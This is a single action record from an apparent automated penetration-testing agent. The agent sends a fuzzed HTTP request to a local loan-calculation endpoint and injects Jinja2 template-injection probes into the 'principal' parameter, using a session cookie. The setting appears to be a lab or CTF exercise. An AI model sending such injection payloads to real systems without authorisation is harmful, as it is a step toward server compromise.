# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":6,"query":{"payment":"100","principal":"{{params::row(v1)}}","term":"60"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"v1":["{%print(lipsum|string|list|length)%}","{%print(1234|string|last)%}","{%print(lipsum|string|first)%}","{%print(1234|string|lower)%}","{%print(lipsum|string|upper)%}","{%print(lipsum|string|reverse)%}"]}},"identifier":"ssti_char_manipulation"}
```

